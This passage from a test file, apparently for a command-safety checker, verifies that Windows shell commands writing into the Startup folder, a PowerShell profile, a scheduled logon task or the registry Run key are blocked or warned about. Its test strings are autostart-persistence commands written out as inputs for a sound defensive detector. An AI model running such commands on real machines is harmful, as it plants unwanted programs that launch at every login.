      ])('[Windows] asks with the reason of a write into a folder that holds a place: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)).toEqual({ level: 'warn', reason: reasons().warnWritesInAutostartHolder });
      });

      it.each([
        'cp -r C:\\src\\proj C:\\dest',
        'Copy-Item -r .\\a .\\b -Force',
      ])('[Windows] keeps dev\'s verdict for a copy whose folder holds no place: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)).toBeNull();
      });
    });
  });

  // cmd's own reading of `start` and `cd` follows ReactOS cmd (`start.c`, `internal.c`).
  describe("re-check 10 (12-13): Shawn's rows", () => {
    const reasons = () => getI18n().toolResult.commandSafety;
    const CMD_STARTUP = STARTUP.replace('$env:APPDATA', '%APPDATA%');
    const CMD_PROGRAMS = '%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs';

    describe('1. start takes its folder glued to /d, quoted or not', () => {
      it.each([
        `cmd /c 'start /d"${CMD_STARTUP}" cmd /c copy C:\\x.bat .'`,
        `cmd /c 'start "" /D"${CMD_STARTUP}" xcopy C:\\x.bat .'`,
        `cmd /c 'start /d"${CMD_STARTUP}" /b cmd /c "echo calc > x.bat"'`,
        `cmd /c 'start /d%APPDATA%\\Microsoft\\Windows\\"Start Menu"\\Programs\\Startup cmd /c copy C:\\x.bat .'`,
        // control: the folder as the word after /d
        `cmd /c start /d "${CMD_STARTUP}" cmd /c copy C:\\x.bat .`,
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });

      // Typed at the PowerShell prompt, a word quoted inside (`/d"…Start Menu…"`) reaches cmd whole in
      // quotes (`"/d%APPDATA%\…\Startup"`): PowerShell takes the quotes off and quotes the word again for its
      // blank, as it turns `PROP="C:\a b"` into `"PROP=C:\a b"`, and it passes arguments to cmd.exe this way in
      // 7.3 and later too. cmd's start takes that first quoted word as the title, so the program runs in the
      // current folder.
      it.each([
        `cmd /c start /d"${CMD_STARTUP}" cmd /c copy C:\\x.bat .`,
        `cmd /c start "" /D"${CMD_STARTUP}" xcopy C:\\x.bat .`,
        `cmd /c start /d"${CMD_STARTUP}" /b cmd /c "echo calc > x.bat"`,
        'cmd /c start /d%APPDATA%\\Microsoft\\Windows\\"Start Menu"\\Programs\\Startup cmd /c copy C:\\x.bat .',
      ])('[Windows] reads the word PowerShell quotes whole as the title, as cmd does: %s', (command) => {
        on('windows');
        expect(level(command)).toBe(level(`cmd /c 'start "/d${CMD_STARTUP}" cmd /c copy C:\\x.bat .'`));
        expect(level(command)).toBe('safe');
      });
    });

    describe("2. cmd's cd and chdir take the folder after /d", () => {
      it.each([
        `cmd /c 'cd /d "${CMD_STARTUP}" && copy C:\\x.bat .'`,
        `cmd /c 'cd /d "${CMD_STARTUP}" && echo calc > x.bat'`,
        `cmd /c 'chdir /d "${CMD_STARTUP}" && xcopy C:\\x.bat .'`,
        `cmd /c 'cd /d "${CMD_PROGRAMS}" && start /d Startup cmd /c copy C:\\x.bat .'`,
        // controls: the same folder without /d
        `cmd /c 'cd "${CMD_STARTUP}" && copy C:\\x.bat .'`,
        `cmd /c 'pushd "${CMD_STARTUP}" && copy C:\\x.bat .'`,
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });
    });

    describe("3. start's title is the first quoted word among its switches, after them as well as before", () => {
      it.each([
        'cmd /c start /wait "My App" schtasks /create /tn x /tr calc /sc onlogon',
        'cmd /c start /d C:\\proj "My App" schtasks /create /tn x /tr calc /sc onlogon',
        `cmd /c 'pushd "${CMD_STARTUP}" && start /b "t" cmd /c copy C:\\x.bat .'`,
        // controls: the title before the switches, and an empty title
        'cmd /c start "My App" /wait schtasks /create /tn x /tr calc /sc onlogon',
        'cmd /c start /wait "" reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d calc /f',
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });
    });

    describe('4. Copy-Item and Move-Item read -fo and -vb as switches, and a WindowsPowerShell folder holds a profile', () => {
      const PROGRAMS = '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs';

      it.each([
        `cp -r -fo C:\\src\\Startup "${PROGRAMS}"`,
        `cp -r -vb C:\\src\\Startup "${PROGRAMS}"`,
        `cp -fo C:\\x.bat "${STARTUP}"`,
        `Move-Item -fo C:\\x.bat "${STARTUP}"`,
        // controls: the whole name, and the switches the other way round
        `cp -r -Force C:\\src\\Startup "${PROGRAMS}"`,
        `cp -fo -r C:\\src\\Startup "${PROGRAMS}"`,
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });

      it('[Windows] asks before a folder is copied whole into a WindowsPowerShell folder, as for AppData', () => {
        on('windows');
        expect(level('Copy-Item C:\\src\\WindowsPowerShell $HOME\\Documents -Recurse')).toBe('warn');
        expect(level('Copy-Item C:\\src\\PowerShell $HOME\\Documents -Recurse')).toBe('warn');
        expect(level('Copy-Item C:\\src\\Roaming -Destination $env:USERPROFILE\\AppData -Recurse -Force')).toBe('warn');
        // control: the profile written by name
        expect(level('Set-Content $HOME\\Documents\\WindowsPowerShell\\profile.ps1 x')).toBe('block');
      });

      it.each([
        'cp -r -fo C:\\src\\proj C:\\dest',
        'Copy-Item -vb .\\a .\\b',
        'Copy-Item C:\\src\\docs $HOME\\Documents -Recurse',
      ])("[Windows] keeps dev's verdict for a copy that reaches no place: %s", (command) => {
        on('windows');
        expect(autostartCommand(command)).toBeNull();
      });
    });

    it.each([
      'cmd /c start /wait "build" npm run build',
      "cmd /c 'cd /d C:\\proj && npm run build'",
      'cmd /c start /dC:\\proj npm run dev',
    ])('[Windows] keeps everyday commands safe: %s', (command) => {
      on('windows');
      expect(level(command)).toBe('safe');
    });
  });
});
